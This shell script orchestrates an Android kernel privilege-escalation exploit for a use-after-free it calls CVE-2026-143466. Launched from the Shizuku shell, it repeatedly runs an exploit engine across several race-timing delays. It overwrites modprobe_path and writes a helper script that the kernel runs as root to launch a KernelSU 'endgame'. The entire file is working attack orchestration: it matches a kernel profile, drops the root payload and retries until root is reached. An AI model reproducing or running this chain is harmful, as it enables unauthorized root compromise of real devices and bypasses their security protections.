#!/system/bin/sh
# CVE-2026-143466 (IPV6_ADDRFORM stale pinet6 UAF) runner, executed through
# Shizuku shell (uid 2000).  The chain overwrites modprobe_path and the kernel
# runs mp143466 as root; that script runs the shared KernelSU endgame.
#
# Multi-band: the reclaim race (slab drop -> kmalloc-2k spray) only aligns on
# some boots.  One oracle attempt per engine process is possible (after the
# first armed close the process parks), but a miss is safe and a parked parent
# can coexist with later attempts.  So try several post-drop delays, one
# engine instance each, and stop on the first hit.  Never kill a parked
# parent; reboot to clean.
set -eu

D=$(cd "$(dirname "$0")" && pwd)
cd "$D"
export TMPDIR="$D"

log() { echo "$*"; }

log "[*] CVE-2026-143466 (IPV6_ADDRFORM stale pinet6 UAF)"
log "[*] uname=$(uname -r)"
log "[*] uid=$(id -u) ctx=$(cat /proc/self/attr/current 2>/dev/null || echo unknown)"

if [ ! -x "$D/143466_engine" ]; then
  log "FAIL=missing_binary"
  exit 1
fi
if [ ! -x "$D/endgame143466" ]; then
  log "FAIL=missing_endgame"
  exit 1
fi

REL="${CVE98260_RELEASE:-$(uname -r)}"
PROFILE=""
for f in "$D"/143466-profiles/*-cve143466-profile.json; do
  [ -f "$f" ] || continue
  R=$(grep -o '"release"[[:space:]]*:[[:space:]]*"[^"]*"' "$f" | head -n1 | sed 's/.*"\([^"]*\)"$/\1/')
  if [ "$R" = "$REL" ]; then PROFILE="$f"; break; fi
done
if [ -z "$PROFILE" ]; then
  log "FAIL=missing_profile ($REL)"
  exit 1
fi
log "[*] profile=$PROFILE"

# Root script the kernel runs through modprobe_path.  It must be self-contained:
# call_usermodehelper gives it a minimal environment.
MP="$D/mp143466"
cat > "$MP" <<'EOF'
#!/system/bin/sh
D=/data/local/tmp/weback/assets
LOG=/data/local/tmp/weback/endgame.log
{
  echo "[mp] uid=$(id -u) ctx=$(cat /proc/self/attr/current 2>/dev/null || echo unknown)"
  "$D/endgame143466" /data/local/tmp/weback/slide.txt
  echo "[mp] ENDGAME_RC=$?"
} > "$LOG" 2>&1
EOF
chmod 755 "$MP"

rm -f /data/local/tmp/weback/endgame.log /data/local/tmp/weback/slide.txt

# Band 0 is the proven config (slab-stability poll + VMTRIG trigger).  Bands
# 1..N add a fixed post-poll delay instead, sweeping the window in case the
# vmstat drop lands at a different phase on this boot.
BANDS="0 150 400 900 1800"
band=0
for DELAY in $BANDS; do
  band=$((band + 1))
  LOG="$D/../run143466_b${band}.log"
  : > "$LOG"
  log "[*] band $band delay=${DELAY}ms"
  if [ "$DELAY" = "0" ]; then
    MODPROBE=1 MODPROBE_PATH="$MP" SLIDE_OUT=/data/local/tmp/weback/slide.txt \
      SKIP_LATE=1 EXIT_ON_MISS=1 VMTRIG=1 \
      "$D/143466_engine" --profile "$PROFILE" 480 4060 >> "$LOG" 2>&1 &
  else
    MODPROBE=1 MODPROBE_PATH="$MP" SLIDE_OUT=/data/local/tmp/weback/slide.txt \
      SKIP_LATE=1 EXIT_ON_MISS=1 DELAY_MS="$DELAY" \
      "$D/143466_engine" --profile "$PROFILE" 480 4060 >> "$LOG" 2>&1 &
  fi
  pid=$!

  i=0
  result=""
  while [ "$i" -lt 170 ]; do
    if [ -f /data/local/tmp/weback/endgame.log ] && grep -q 'ROOT DONE' /data/local/tmp/weback/endgame.log 2>/dev/null; then
      sync
      log "RUN_OK band=$band pid=$pid"
      exit 0
    fi
    if [ -f /data/local/tmp/weback/endgame.log ] && grep -q 'ENDGAME_RC=' /data/local/tmp/weback/endgame.log 2>/dev/null; then
      result="endgame_rc"
      break
    fi
    if grep -q 'PARKED_FAIL' "$LOG" 2>/dev/null; then
      result="parked_fail"
      break
    fi
    if grep -q 'ORACLE_MISS' "$LOG" 2>/dev/null; then
      result="oracle_miss"
      break
    fi
    # Fast-fail: engine finished its main loop and parked, but the modprobe
    # payload never produced an endgame log.  Give it a short grace, then move
    # on instead of burning the full 170s watchdog on a parked parent.
    if grep -q 'MAIN_DONE' "$LOG" 2>/dev/null; then
      grace=0
      while [ "$grace" -lt 10 ]; do
        [ -f /data/local/tmp/weback/endgame.log ] && break
        sleep 1; grace=$((grace + 1))
      done
      if ! grep -q 'ROOT DONE' /data/local/tmp/weback/endgame.log 2>/dev/null; then
        result="endgame_fail"
        break
      fi
    fi
    if ! kill -0 "$pid" 2>/dev/null; then
      # EXIT_ON_MISS clean exit (rc 3): no close was issued, nothing parked.
      result="oracle_miss"
      break
    fi
    sleep 1
    i=$((i + 1))
  done
  log "[*] band $band result=${result:-timeout} (attempt left alive; do not kill)"
done
log "RUN_FAIL all_bands_missed"
exit 1
